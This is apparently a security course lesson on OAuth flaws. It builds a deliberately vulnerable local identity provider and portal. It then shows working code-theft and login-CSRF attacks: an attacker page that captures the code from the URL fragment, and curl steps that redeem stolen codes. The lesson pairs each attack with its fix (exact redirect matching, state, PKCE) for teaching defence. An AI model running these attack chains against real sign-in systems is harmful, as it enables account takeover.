# Lesson 21.16: OAuth flaws and subdomain takeover

Module 21: Web and API security · about 95 minutes · status: reviewed · facts checked 2026-12-03

## Why this matters

OAuth's authors saw this lesson's first attack coming. RFC 6749, the OAuth 2.0 standard from 2012, warns in section 10.15 that if an authorization server lets a client register only part of its redirect address, an attacker can use an open redirector on the client's own site to build an address that passes the check and still delivers the code or token to the attacker. More than twelve years later RFC 9700, the current best practice, still had to make the fix a rule: authorization servers must compare redirect addresses as exact strings, and neither clients nor servers may expose open redirectors.

The same RFC describes an attacker who takes over a subdomain the client trusts and so impersonates the client. OWASP's Subdomain Takeover Prevention Cheat Sheet lists sign-in flows that allow such a subdomain as a redirect target among the first things a takeover breaks, next to cookies scoped to the parent domain. [Releasing safely](../20_Secure_development_and_supply_chain/20-07_safe-releases.md) (Lesson 20.7) found a DNS name with no owner pointing at a deleted service and promised Module 21 would show what that costs.

This lesson builds Northstar's sign-in the way a team in a hurry might: an identity provider that trusts any address on the portal, a portal with a "return to" link, no `state` and no PKCE, and one session cookie for every Northstar site. You'll steal Dana's (`dana`) code from a real browser, sign her browser in to the attacker's account, take over a forgotten subdomain, and fix each one. Then you'll build the monitor that would have caught the dangling name before anyone claimed it.

## Before you start

- Recall the authorization-code flow, the front and back channels, exact redirect matching, `state` and PKCE from [Single sign-on and federation](../10_Identity_and_access/10-05_sso.md) (Lesson 10.5). This lesson attacks a flow that leaves each of them out.
- Recall open redirects, scheme-relative addresses and same-site versus cross-site pages from [Redirects, framing and CSRF bypasses](21-14_redirects-framing-and-csrf-bypasses.md) (Lesson 21.14). The first attack here chains one.
- Recall the ownerless DNS name that [Releasing safely](../20_Secure_development_and_supply_chain/20-07_safe-releases.md) (Lesson 20.7) flagged during decommissioning, and Certificate Transparency's public logs from [Certificates and PKI](../09_Cryptography_and_PKI/09-04_pki.md) (Lesson 9.4).
- Recall the ModSecurity firewall with the Core Rule Set and its paranoia levels from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9).
- A terminal: WSL2 Ubuntu 24.04 (or an Ubuntu 24.04 VM) as an ordinary user, with Python 3 and curl, and Firefox ESR, geckodriver and Selenium in `~/m21-venv` from [The browser security model](21-01_browser-security.md) (Lesson 21.1). Nothing new is installed. Check them with the block below; if a command reports `not found` or `No module named`, run the install blocks in [The browser security model](21-01_browser-security.md) (Lesson 21.1) first.

**Linux**

```bash
# Print the Firefox ESR, geckodriver, Selenium and curl versions this lesson drives
firefox-esr --version; ~/m21-venv/bin/geckodriver --version | head -1; ~/m21-venv/bin/python3 -c "import selenium; print('Selenium', selenium.__version__)"; curl --version | head -1 | cut -d' ' -f1-2
```

```text
Mozilla Firefox 153.6.0esr
geckodriver 0.37.1 (300705c65d1b 2026-07-17 09:25 +0000)
Selenium 4.52.0
curl 8.5.0
```

- For the firewall example only: ModSecurity and the Core Rule Set from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9). Without them, skip that one block.

Every name in this lesson ends in `.localhost`, a name reserved for the local machine. In the course's runs both Firefox and curl sent every such name, such as `idp.northstar.localhost`, to `127.0.0.1` with no DNS setup at all, so the identity provider, the portal and a hosting platform can each have a realistic name on one machine. The attacker's site is plain `localhost`. The course ran every block on December 3, 2026 in WSL2 Ubuntu 24.04 with Python 3.12.3 and the versions above. Codes, session IDs and times differ on every run. The users are made up. Every service listens on `127.0.0.1` only and stops at the end of its block.

You read Python in this lesson. [Reading Python and Bash scripts](../03_Linux_fundamentals/03-09_reading-python-and-bash-scripts.md) (Lesson 3.9) shows how.

## What you'll be able to do

- Steal an authorization code through a prefix redirect check and an open redirect on the client, and fix both.
- Explain login CSRF and authorization code injection, and show how `state` and PKCE stop each.
- Take over a subdomain whose DNS record points at a deleted site, and show what a parent-domain cookie gives away.
- Build a monitor that flags dangling and foreign DNS records, and say what the logs and the firewall show of each attack.

## Stealing the code through a loose redirect check

### The problem

The research portal signs users in through Northstar's identity provider. The identity provider was meant to send codes only to `http://portal.northstar.localhost:21162/callback`, but Joe Doe (`jdoe`) registered the portal's whole address, `http://portal.northstar.localhost:21162/`, "so new pages don't need a ticket". The portal has a `/go?next=` link that returns users to the page they were on, and the identity provider also offers `response_mode=fragment`, which puts the code after a `#` instead of a `?`. Maya Patel (`mpatel`) asks whether any of that matters if the redirect still goes to the portal.

### Three small permissions that add up

Each of Joe's choices is harmless alone. Together they hand Dana's code to anyone who can get her to click a link.

- **A prefix check on `redirect_uri`.** Any address that starts with the registered text passes, so `http://portal.northstar.localhost:21162/go?next=...` is accepted as one of the portal's own. That is the partial registration RFC 6749 section 10.15 warns about.
- **An open redirect on the client.** `/go` sends the browser wherever `next` says, as in [Redirects, framing and CSRF bypasses](21-14_redirects-framing-and-csrf-bypasses.md) (Lesson 21.14). RFC 9700 says clients must not expose one, because it can carry codes and tokens out.
- **A code in the fragment.** The browser never sends the part after `#` to a server, so the portal's `/go` route never sees the code. But when a redirect's new address has no fragment of its own, the browser keeps the old one. RFC 9700 section 4.1.2 describes this fragment reattachment carrying tokens through an open redirector, and in the course's Firefox runs it carried the code straight to the attacker's page.

Then the code has to be redeemed. The portal is a confidential client, so only its server, with its client secret, can exchange a code. The attacker doesn't need the secret. They open the portal's own callback with Dana's code, and the portal exchanges it for them. The portal can't tell, because it never checks which browser started the sign-in. Feeding a stolen code into the client's callback like this is **authorization code injection**, and RFC 9700 section 4.5 names PKCE as the defense. One last check could still have stopped it here: RFC 6749 section 4.1.3 says the identity provider must refuse a token request whose `redirect_uri` differs from the one in the authorization request, and the found identity provider skips that check because "the portal has only one redirect".

![Six steps from a link to a stolen sign-in: a prefix check accepts the portal's /go address, the code arrives in the fragment, /go redirects to the attacker, the browser keeps the fragment, and the attacker feeds the code to the portal's callback. Exact redirect matching, no open redirect, PKCE or the token-request redirect check each stops it.](assets/21-16-code-theft-chain.svg)

### Worked example: Dana clicks a link

The block makes the lab folder and writes six files. `idp_app.py` is the identity provider, `found` or `fixed`; for this lesson, `/login?user=NAME` signs a user in to it directly. `portal_app.py` is the portal, also `found` or `fixed`. `evil.py` is the attacker's site on `localhost:21169`: its `/catch` page shows whatever arrives in the address's fragment and saves it in `loot.log`. `browse.py` signs a user in to the identity provider in a fresh headless Firefox, opens each page it's given and prints where the browser ended up and what the page shows. `oalog.py` prints either app's log, and `lab.sh` holds the helpers and addresses.

Dana is signed in to the identity provider. She opens the attacker's link: a real `/authorize` address on the real identity provider, asking for a code for the real portal. Then the attacker, with curl and no browser session of their own, takes the code from `loot.log` and opens the portal's callback with it.

**Linux**

```bash
# Make the lab folder and move into it
mkdir -p ~/m21lab/oauth && cd ~/m21lab/oauth
# Write idp_app.py: the identity provider in found or fixed mode, logging every decision
cat > idp_app.py <<'PY'
"""Teaching lab: a tiny OAuth authorization server ("Northstar's identity provider") in found or fixed mode.
Made-up users and one client. Binds to 127.0.0.1 only. Usage: python3 idp_app.py found|fixed PORT"""
import base64, hashlib, json, secrets, sys, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, quote, urlsplit

MODE, PORT = sys.argv[1], int(sys.argv[2])
CLIENT = {'id': 'portal', 'secret': 'nsc-FAKE-portal-secret',
          'redirect': 'http://portal.northstar.localhost:21162/callback',      # the one registered redirect
          'prefix': 'http://portal.northstar.localhost:21162/'}               # what the found check compares
SESSIONS, CODES = {}, {}
LOG = open('%s-idp.log' % MODE, 'a')


def redirect_ok(uri):
    if MODE == 'found':                 # "anything on the portal is ours"
        return uri.startswith(CLIENT['prefix'])
    return uri == CLIENT['redirect']    # fixed: exact string match


def s256(verifier):
    return base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).rstrip(b'=').decode()


class IdP(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def note(self, **kw):
        LOG.write(json.dumps(dict({'time': time.strftime('%H:%M:%S'), 'path': urlsplit(self.path).path}, **kw)) + '\n')
        LOG.flush()

    def send(self, code, body, headers=()):
        self.send_response(code)
        self.send_header('Content-Type', 'text/html' if body.startswith('<') else 'application/json')
        for k, v in headers:
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body.encode())

    def user(self):
        for part in (self.headers.get('Cookie') or '').split(';'):
            name, _, value = part.strip().partition('=')
            if name == 'idp' and value in SESSIONS:
                return SESSIONS[value]

    def do_GET(self):
        url = urlsplit(self.path)
        q = {k: v[0] for k, v in parse_qs(url.query).items()}
        if url.path == '/login':                       # lab shortcut: /login?user=NAME signs that user in
            sid = secrets.token_urlsafe(16)
            SESSIONS[sid] = q.get('user', 'dana')
            self.note(user=SESSIONS[sid], decision='signed in')
            return self.send(200, '<p id="r">signed in to the identity provider as %s</p>' % SESSIONS[sid],
                             [('Set-Cookie', 'idp=%s; Path=/; HttpOnly; SameSite=Lax' % sid)])
        if url.path != '/authorize':
            return self.send(404, '<p id="r">not found</p>')
        user, uri = self.user(), q.get('redirect_uri', '')
        mode = q.get('response_mode', 'query')
        info = dict(user=user, client=q.get('client_id'), redirect_uri=uri, state='state' in q,
                    pkce=q.get('code_challenge_method', '-'), response_mode=mode)
        if q.get('client_id') != CLIENT['id'] or not redirect_ok(uri):
            self.note(decision='refused: redirect_uri', **info)
            return self.send(400, '<p id="r">refused: redirect_uri does not match the registered one</p>')
        if MODE == 'fixed' and (q.get('code_challenge_method') != 'S256' or mode != 'query'):
            self.note(decision='refused: PKCE S256 and query mode required', **info)
            return self.send(400, '<p id="r">refused: PKCE S256 and response_mode=query are required</p>')
        if not user:
            self.note(decision='refused: not signed in', **info)
            return self.send(401, '<p id="r">sign in to the identity provider first</p>')
        code = secrets.token_urlsafe(12)
        CODES[code] = {'user': user, 'redirect_uri': uri, 'challenge': q.get('code_challenge'), 'used': False,
                       'expires': time.time() + 600}
        sep = '#' if mode == 'fragment' else ('&' if '?' in uri else '?')
        extra = ('&state=' + quote(q['state'], safe='')) if 'state' in q else ''
        self.note(decision='code issued', **info)
        self.send(302, '', [('Location', uri + sep + 'code=' + code + extra)])

    def do_POST(self):                                 # /token: the back channel
        f = {k: v[0] for k, v in parse_qs(self.rfile.read(int(self.headers.get('Content-Length') or 0)).decode()).items()}
        c = CODES.get(f.get('code', ''))
        info = dict(client=f.get('client_id'), verifier='code_verifier' in f)
        if f.get('client_id') != CLIENT['id'] or f.get('client_secret') != CLIENT['secret']:
            reason = 'client authentication failed'
        elif not c or c['expires'] < time.time():
            reason = 'unknown or expired code'
        elif c['used']:
            reason = 'code already used'
        elif MODE == 'fixed' and f.get('redirect_uri') != c['redirect_uri']:   # found: "the portal has one redirect"
            reason = 'redirect_uri differs from the authorization request'
        elif (c['challenge'] or MODE == 'fixed') and s256(f.get('code_verifier', '')) != c['challenge']:
            reason = 'code_verifier does not match the code_challenge'
        else:
            c['used'] = True
            self.note(user=c['user'], decision='token issued', **info)
            return self.send(200, json.dumps({'access_token': secrets.token_urlsafe(16), 'user': c['user']}))
        self.note(user=c and c['user'], decision='refused: ' + reason, **info)
        self.send(400, json.dumps({'error': 'invalid_grant', 'reason': reason}))


ThreadingHTTPServer(('127.0.0.1', PORT), IdP).serve_forever()
PY
# Write portal_app.py: the portal, an OAuth client of the identity provider, in found or fixed mode
cat > portal_app.py <<'PY'
"""Teaching lab: the research portal, an OAuth client of the identity provider, in found or fixed mode.
Binds to 127.0.0.1 only. Usage: python3 portal_app.py found|fixed PORT"""
import base64, hashlib, json, secrets, sys, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlencode, urlsplit
from urllib.request import Request, urlopen
from urllib.error import HTTPError

MODE, PORT = sys.argv[1], int(sys.argv[2])
IDP = 'http://idp.northstar.localhost:21161'          # where browsers are sent
TOKEN = 'http://127.0.0.1:21161/token'                # the back channel, server to server
ME = 'http://portal.northstar.localhost:21162'
CALLBACK = ME + '/callback'
SECRET = 'nsc-FAKE-portal-secret'
SESSIONS, PENDING = {}, {}                            # portal sessions; fixed mode: logins in progress
LOG = open('%s-portal.log' % MODE, 'a')


class Portal(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def cookies(self):
        out = {}
        for part in (self.headers.get('Cookie') or '').split(';'):
            name, _, value = part.strip().partition('=')
            out[name] = value
        return out

    def send(self, code, body, headers=(), **kw):
        self.send_response(code)
        self.send_header('Content-Type', 'text/html')
        for k, v in headers:
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body.encode())
        LOG.write(json.dumps(dict({'time': time.strftime('%H:%M:%S'), 'path': self.path[:110], 'status': code,
                                   'user': SESSIONS.get(self.cookies().get('portal'))}, **kw)) + '\n')
        LOG.flush()

    def go(self, where, headers=(), **kw):
        self.send(302, '', [('Location', where)] + list(headers), **kw)

    def do_GET(self):
        url = urlsplit(self.path)
        q = {k: v[0] for k, v in parse_qs(url.query).items()}
        c = self.cookies()
        if url.path == '/start':
            p = {'response_type': 'code', 'client_id': 'portal', 'redirect_uri': CALLBACK}
            extra = []
            if MODE == 'fixed':                       # state bound to this browser, and PKCE
                pre, state, verifier = secrets.token_urlsafe(16), secrets.token_urlsafe(16), secrets.token_urlsafe(48)
                PENDING[pre] = {'state': state, 'verifier': verifier}
                challenge = base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).rstrip(b'=').decode()
                p.update(state=state, code_challenge=challenge, code_challenge_method='S256')
                extra = [('Set-Cookie', 'pre=%s; Path=/callback; HttpOnly; SameSite=Lax' % pre)]
            return self.go(IDP + '/authorize?' + urlencode(p), extra)
        if url.path == '/callback':
            form = {'grant_type': 'authorization_code', 'code': q.get('code', ''), 'redirect_uri': CALLBACK,
                    'client_id': 'portal', 'client_secret': SECRET}
            if MODE == 'fixed':
                pend = PENDING.pop(c.get('pre', ''), None)
                if not pend or not secrets.compare_digest(pend['state'], q.get('state', '')):
                    return self.send(400, '<p id="r">sign-in refused: state does not match this browser</p>',
                                     decision='refused: state')
                form['code_verifier'] = pend['verifier']
            try:
                answer = json.load(urlopen(Request(TOKEN, urlencode(form).encode()), timeout=10))
            except HTTPError as e:
                reason = json.load(e).get('reason')
                return self.send(400, '<p id="r">sign-in failed: %s</p>' % reason, decision='token refused: ' + reason)
            sid = secrets.token_urlsafe(16)
            SESSIONS[sid] = answer['user']
            if MODE == 'found':                       # one cookie for every Northstar site, readable by scripts
                cookie = 'portal=%s; Domain=northstar.localhost; Path=/; SameSite=Lax' % sid
            else:                                     # this host only, never readable by scripts
                cookie = 'portal=%s; Path=/; HttpOnly; SameSite=Lax' % sid
            return self.go('/me', [('Set-Cookie', cookie)], decision='signed in as ' + answer['user'])
        if url.path == '/go':                         # "return to where you were"
            nxt = q.get('next', '/me')
            if MODE == 'fixed' and not (nxt.startswith('/') and not nxt.startswith('//') and '\\' not in nxt):
                nxt = '/me'
            return self.go(nxt, decision='redirect to ' + nxt[:60])
        if url.path == '/me':
            user = SESSIONS.get(c.get('portal'))
            return self.send(200, '<p id="r">%s</p>' % ('signed in to the portal as ' + user if user else 'not signed in'))
        self.send(404, '<p id="r">not found</p>')


ThreadingHTTPServer(('127.0.0.1', PORT), Portal).serve_forever()
PY
# Write evil.py: the attacker's site on localhost, with /catch and /csrf
cat > evil.py <<'PY'
"""Teaching lab: the attacker's site on localhost. /catch keeps whatever arrives in the address's fragment; /csrf sends the
visitor's browser to the portal's callback with a code the attacker chose. Usage: python3 evil.py PORT"""
import json, sys, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlencode, urlsplit

PORT = int(sys.argv[1])
PORTAL = 'http://portal.northstar.localhost:21162'
LOOT = open('loot.log', 'a')
CATCH = '''<p id="r">wait</p><script>
const got = location.hash.slice(1);
document.getElementById("r").textContent = got ? "caught " + got : "nothing caught";
fetch("/loot?" + got);
</script>'''


class Evil(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def do_GET(self):
        url = urlsplit(self.path)
        q = {k: v[0] for k, v in parse_qs(url.query).items()}
        if url.path == '/catch':
            body = CATCH
        elif url.path == '/loot':
            LOOT.write(json.dumps(dict(q, time=time.strftime('%H:%M:%S'))) + '\n'); LOOT.flush()
            body = 'ok'
        elif url.path == '/csrf':                    # "see the new dataset": sends the browser to the attacker's code
            body = '<p id="r">wait</p><script>location = %s;</script>' % json.dumps(PORTAL + '/callback?' + urlencode(q))
        else:
            body = '<p id="r">nothing here</p>'
        self.send_response(200)
        self.send_header('Content-Type', 'text/html')
        self.end_headers()
        self.wfile.write(body.encode())


ThreadingHTTPServer(('127.0.0.1', PORT), Evil).serve_forever()
PY
# Write browse.py: sign a user in, open each page in a fresh headless Firefox and print where it ended up
cat > browse.py <<'PY'
"""Teaching lab: open pages in a real headless Firefox (fresh profile) as one user, and print where each one ended up and
what it shows. --as NAME signs NAME in to the identity provider first. Usage: browse.py [--as NAME] URL..."""
import os, shutil, sys, time
try:
    from selenium import webdriver
    from selenium.webdriver.firefox.service import Service
except ImportError:
    sys.exit('Selenium not found: run this with ~/m21-venv/bin/python3 (see Lesson 21.1)')
args = sys.argv[1:]
who = None
if args[:1] == ['--as']:
    who, args = args[1], args[2:]
FIREFOX = os.environ.get('FIREFOX') or shutil.which('firefox-esr') or '/usr/bin/firefox-esr'
GECKO = (os.environ.get('GECKODRIVER') or shutil.which('geckodriver')
         or os.path.join(os.path.dirname(sys.executable), 'geckodriver'))
opts = webdriver.FirefoxOptions()
opts.add_argument('-headless')
opts.binary_location = FIREFOX
b = webdriver.Firefox(options=opts, service=Service(GECKO, log_output='/dev/null'))
b.set_page_load_timeout(15)
try:
    if who:
        b.get('http://idp.northstar.localhost:21161/login?user=' + who)
    for page in args:
        b.get(page)
        time.sleep(1)
        shown = ''
        for _ in range(25):
            found = b.find_elements('id', 'r')
            shown = found[0].text if found else b.find_element('tag name', 'body').text
            if shown != 'wait':
                break
            time.sleep(0.2)
        print('ended at %s\n    shows: %s' % (b.current_url.split('//')[1][:90], shown[:150]))
finally:
    b.quit()
PY
# Write oalog.py: print either app's log one request per line
cat > oalog.py <<'PY'
"""Print the identity provider's or the portal's log one request per line (teaching tool). Usage: python3 oalog.py LOG"""
import json, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    if e['path'] == '/favicon.ico':
        continue
    if 'redirect_uri' in e:                            # identity provider, /authorize
        print('%s user=%s redirect_uri=%s mode=%s state=%s pkce=%s -> %s' % (
            e['path'], e.get('user') or '-', e['redirect_uri'][:80], e['response_mode'], 'yes' if e['state'] else 'no',
            e['pkce'], e['decision']))
    elif 'verifier' in e:                              # identity provider, /token
        print('%s user=%s verifier=%s -> %s' % (e['path'], e.get('user') or '-', 'yes' if e['verifier'] else 'no', e['decision']))
    elif 'status' in e:                                # portal
        print('%-62s %s user=%s %s' % (e['path'][:62], e['status'], e.get('user') or '-', e.get('decision', '')))
    else:                                              # identity provider, /login
        print('%s user=%s -> %s' % (e['path'], e.get('user'), e['decision']))
PY
# Write lab.sh: wait_port, call, enc, loc (print a redirect's target), the three addresses and B for browse.py
cat > lab.sh <<'SH'
# Helpers for this lesson: every name ends in .localhost, which always means this machine (127.0.0.1).
wait_port() { for i in $(seq 50); do (echo > /dev/tcp/127.0.0.1/$1) 2>/dev/null && return; sleep 0.2; done; echo "port $1 not ready"; }
call() { curl --noproxy '*' -s -m 20 "$@"; }
enc() { python3 -c 'import sys, urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$1"; }
loc() { call -o /dev/null -w '%{redirect_url}' "$@"; }
IDP=http://idp.northstar.localhost:21161; PORTAL=http://portal.northstar.localhost:21162; EVIL=http://localhost:21169
B="$HOME/m21-venv/bin/python3 browse.py"
SH
# Load the helpers
. ./lab.sh
# Start the found identity provider, the found portal and the attacker's site in the background
python3 idp_app.py found 21161 & I=$!; python3 portal_app.py found 21162 & P=$!; python3 evil.py 21169 & E=$!
# Wait until all three answer
wait_port 21161; wait_port 21162; wait_port 21169
# Build the attacker's link: a real authorization request whose redirect_uri is the portal's /go, pointing at /catch
LINK="$IDP/authorize?response_type=code&client_id=portal&response_mode=fragment&redirect_uri=$(enc "$PORTAL/go?next=$EVIL/catch")"
# dana, signed in to the identity provider, opens the link in her browser
$B --as dana "$LINK"
# The attacker takes the code from loot.log
CODE=$(python3 -c "import json; print(json.loads(open('loot.log').readlines()[-1])['code'])")
# The attacker opens the portal's callback with dana's code, keeping the portal's cookie in attacker.jar
call -c attacker.jar -o /dev/null "$PORTAL/callback?code=$CODE"
# The attacker asks the portal who they are
call -b attacker.jar "$PORTAL/me"; echo
# Stop all three and wait for them to exit
kill $I $P $E; wait 2>/dev/null
# Keep a copy of this run's identity provider log for Try it Part 2
cp found-idp.log theft-idp.log
# Show the identity provider's log, then the portal's
echo '--- identity provider'; python3 oalog.py found-idp.log; echo '--- portal'; python3 oalog.py found-portal.log
```

```text
ended at localhost:21169/catch#code=b2xq1HPUx6creHLc
    shows: caught code=b2xq1HPUx6creHLc
<p id="r">signed in to the portal as dana</p>
--- identity provider
/login user=dana -> signed in
/authorize user=dana redirect_uri=http://portal.northstar.localhost:21162/go?next=http://localhost:21169/catch mode=fragment state=no pkce=- -> code issued
/token user=dana verifier=no -> token issued
--- portal
/go?next=http://localhost:21169/catch                          302 user=- redirect to http://localhost:21169/catch
/callback?code=b2xq1HPUx6creHLc                                302 user=- signed in as dana
/me                                                            200 user=dana 
```

Dana's browser ended on the attacker's page with her code in the address. Her click went to the real identity provider, which saw her session and issued a code for the portal. The identity provider sent the browser to the portal's `/go` with the code after `#`, and the portal sent it on to `localhost:21169/catch` with the fragment still attached. Then the attacker, who never signed in anywhere, became Dana on the portal.

Read the logs as a defender would. The identity provider's log has the clue: an authorization for the portal whose `redirect_uri` is `/go?next=http://localhost:21169...`, in `fragment` mode, with no `state` and no PKCE. The portal's log shows `/go` redirecting to `localhost`, and a moment later a `/callback` that signs in Dana from a request with no portal session at all. Neither app saw the code travel to the attacker, because it moved inside the browser.

### Worked example: an exact match

The fixed identity provider compares `redirect_uri` with the one registered address as an exact string, accepts only `response_mode=query`, requires PKCE and checks at `/token` that the `redirect_uri` matches the authorization request. The fixed portal's `/go` accepts only a path on the portal itself. The block repeats Dana's click, then lets her sign in normally through the portal's `/start`.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/oauth && . ./lab.sh
# Start the fixed identity provider, the fixed portal and the attacker's site in the background
python3 idp_app.py fixed 21161 & I=$!; python3 portal_app.py fixed 21162 & P=$!; python3 evil.py 21169 & E=$!
# Wait until all three answer
wait_port 21161; wait_port 21162; wait_port 21169
# Rebuild the attacker's link
LINK="$IDP/authorize?response_type=code&client_id=portal&response_mode=fragment&redirect_uri=$(enc "$PORTAL/go?next=$EVIL/catch")"
# dana opens the link, then signs in to the portal the normal way
$B --as dana "$LINK" "$PORTAL/start"
# Stop all three and wait for them to exit
kill $I $P $E; wait 2>/dev/null
# Show the fixed identity provider's log
python3 oalog.py fixed-idp.log
```

```text
ended at idp.northstar.localhost:21161/authorize?response_type=code&client_id=portal&response_mode=
    shows: refused: redirect_uri does not match the registered one
ended at portal.northstar.localhost:21162/me
    shows: signed in to the portal as dana
/login user=dana -> signed in
/authorize user=dana redirect_uri=http://portal.northstar.localhost:21162/go?next=http://localhost:21169/catch mode=fragment state=no pkce=- -> refused: redirect_uri
/authorize user=dana redirect_uri=http://portal.northstar.localhost:21162/callback mode=query state=yes pkce=S256 -> code issued
/token user=dana verifier=yes -> token issued
```

The link stopped at the identity provider, which logged the refused `redirect_uri` with the attacker's address in it. Dana's real sign-in went through with `state` and PKCE, and the portal gave her a session. Any one of the fixes would have broken the chain; the exact match stops it first and leaves a log line worth alerting on.

### Check your understanding

1. The found identity provider sent the code to the portal's own address. How did the code reach the attacker's site?
2. The attacker never had the portal's client secret. How did they exchange Dana's code anyway?
3. Name three checks, any one of which would have stopped this attack.

## Codes in the wrong session, state and PKCE

### The problem

With the redirect fixed, Maya moves on to the callback. The found portal takes any code it's handed at `/callback` and signs in whoever the code belongs to. Joe argues that's harmless now: a code can only reach the real callback, and only the user who signed in can have one. Maya asks two questions. What if the attacker hands the victim a code? And what if a victim's code leaks some other way before the portal uses it?

### Who started this sign-in?

Both questions are about the same missing link: the portal never checks that the browser finishing a sign-in is the one that started it.

The first case runs the attack backwards. Mallory (`mallory`) signs in to the identity provider as herself, gets a code for her own account, and doesn't use it. She puts it in a page that sends Dana's browser to the portal's callback with that code. The portal exchanges it and signs Dana in as `mallory`. Dana sees the portal working normally; anything she uploads or types now lands in `mallory`'s account. This is **login CSRF**: a forged request that signs the victim in to an account the attacker controls. RFC 6749 section 10.12 describes this injection of the attacker's own code and requires the client to protect its redirect address against it by binding each request to the browser, usually with the `state` parameter.

The second case is the authorization code injection of the last section, with any leak at all as the starting point: a proxy log, browser history, a malicious extension. `state` doesn't stop it, because the attacker can start their own sign-in at the portal, get a valid `state` for their own browser, and put the victim's code next to it. PKCE does. The portal keeps a secret `code_verifier` for each sign-in and sends only its hash to the identity provider. At `/token` the identity provider checks that the verifier hashes to the challenge stored with the code. An injected code arrives in a session whose verifier belongs to a different sign-in, and RFC 9700 section 4.5.3.1 says that check then fails.

### Worked example: Dana is signed in as Mallory

Mallory signs in to the found identity provider with curl and asks for a code for the portal. `loc` prints where the identity provider redirects, and the code is in that address. Then Dana visits the attacker's page `/csrf`, which sends her browser to the portal's callback with Mallory's code.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/oauth && . ./lab.sh
# Start fresh found logs, then the found identity provider, the found portal and the attacker's site in the background
rm -f found-idp.log found-portal.log; python3 idp_app.py found 21161 & I=$!; python3 portal_app.py found 21162 & P=$!; python3 evil.py 21169 & E=$!
# Wait until all three answer
wait_port 21161; wait_port 21162; wait_port 21169
# mallory signs in to the identity provider as herself, keeping its cookie in mallory.jar
call -c mallory.jar -o /dev/null "$IDP/login?user=mallory"
# mallory asks for a code for the portal and prints where the identity provider would send it
L=$(loc -b mallory.jar "$IDP/authorize?response_type=code&client_id=portal&redirect_uri=$(enc "$PORTAL/callback")"); echo "$L"
# Keep only the code from that address
MC=$(python3 -c "import sys, urllib.parse as u; print(u.parse_qs(u.urlsplit(sys.argv[1]).query)['code'][0])" "$L")
# dana opens the attacker's page, which sends her browser to the portal's callback with mallory's code
$B --as dana "$EVIL/csrf?code=$MC"
# Stop all three and wait for them to exit
kill $I $P $E; wait 2>/dev/null
# Show the portal's log
python3 oalog.py found-portal.log
```

```text
http://portal.northstar.localhost:21162/callback?code=JzXcGv8IuSkHFWkh
ended at portal.northstar.localhost:21162/me
    shows: signed in to the portal as mallory
/callback?code=JzXcGv8IuSkHFWkh                                302 user=- signed in as mallory
/me                                                            200 user=mallory 
```

Dana's browser is signed in to the portal as `mallory`. The portal's log shows a `/callback` with no `state` that signed in Mallory, and nothing about it says that a different browser asked for the code. Only the identity provider's log could connect the two: Mallory's code was requested by one client session and redeemed by another.

### Worked example: state and PKCE

The fixed portal's `/start` makes three random values for each sign-in: an ID for the sign-in kept in a cookie only the callback receives, a `state`, and a PKCE `code_verifier`. It sends the `state` and the verifier's SHA-256 hash to the identity provider. At `/callback` it refuses any `state` that isn't the one it gave this browser, and it sends the verifier with the code. The block runs both attacks against it. Mallory first prepares a valid code of her own through the portal's `/start`, `state` included, and sends Dana to the callback with both. Then Dana's code leaks: the block plays the leak with curl, starting Dana's sign-in and stopping before her code is used. Mallory starts her own sign-in, so her `state` is valid, and offers Dana's code with it. Last, Dana's own browser finishes her sign-in.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/oauth && . ./lab.sh
# Start fresh fixed logs, then the fixed identity provider, the fixed portal and the attacker's site in the background
rm -f fixed-idp.log fixed-portal.log; python3 idp_app.py fixed 21161 & I=$!; python3 portal_app.py fixed 21162 & P=$!; python3 evil.py 21169 & E=$!
# Wait until all three answer
wait_port 21161; wait_port 21162; wait_port 21169
# mallory signs in to the identity provider as herself
call -c mallory.jar -o /dev/null "$IDP/login?user=mallory"
# mallory starts a sign-in at the portal, follows it to the identity provider and keeps the callback address it returns
L=$(loc -b mallory.jar "$(loc -c mallory.jar -b mallory.jar "$PORTAL/start")")
# dana opens the attacker's page with mallory's code and state
$B --as dana "$EVIL/csrf?$(python3 -c "import sys, urllib.parse as u; print(u.urlsplit(sys.argv[1]).query)" "$L")"
# The leak: dana's sign-in is started and her code taken before her browser can use it
call -c dana.jar -o /dev/null "$IDP/login?user=dana"
# Follow dana's sign-in to the identity provider and keep the callback address with her code
DL=$(loc -b dana.jar "$(loc -c dana.jar -b dana.jar "$PORTAL/start")")
# Keep dana's code
DC=$(python3 -c "import sys, urllib.parse as u; print(u.parse_qs(u.urlsplit(sys.argv[1]).query)['code'][0])" "$DL")
# mallory starts her own sign-in at the portal and keeps the state it gives her
MS=$(python3 -c "import sys, urllib.parse as u; print(u.parse_qs(u.urlsplit(sys.argv[1]).query)['state'][0])" "$(loc -c mallory.jar -b mallory.jar "$PORTAL/start")")
# mallory offers dana's code with her own valid state
call -b mallory.jar "$PORTAL/callback?code=$DC&state=$MS"; echo
# dana's own browser finishes her sign-in with the same code
call -b dana.jar -c dana.jar -o /dev/null "$DL"
# dana asks the portal who she is
call -b dana.jar "$PORTAL/me"; echo
# Stop all three and wait for them to exit
kill $I $P $E; wait 2>/dev/null
# Keep a copy of this run's identity provider log for Try it Part 2
cp fixed-idp.log pkce-idp.log
# Show the identity provider's log, then the portal's
echo '--- identity provider'; python3 oalog.py fixed-idp.log; echo '--- portal'; python3 oalog.py fixed-portal.log
```

```text
ended at portal.northstar.localhost:21162/callback?code=Ipams7xSr0XLyx6C&state=JpJsrurggbSlSa11aEOO
    shows: sign-in refused: state does not match this browser
<p id="r">sign-in failed: code_verifier does not match the code_challenge</p>
<p id="r">signed in to the portal as dana</p>
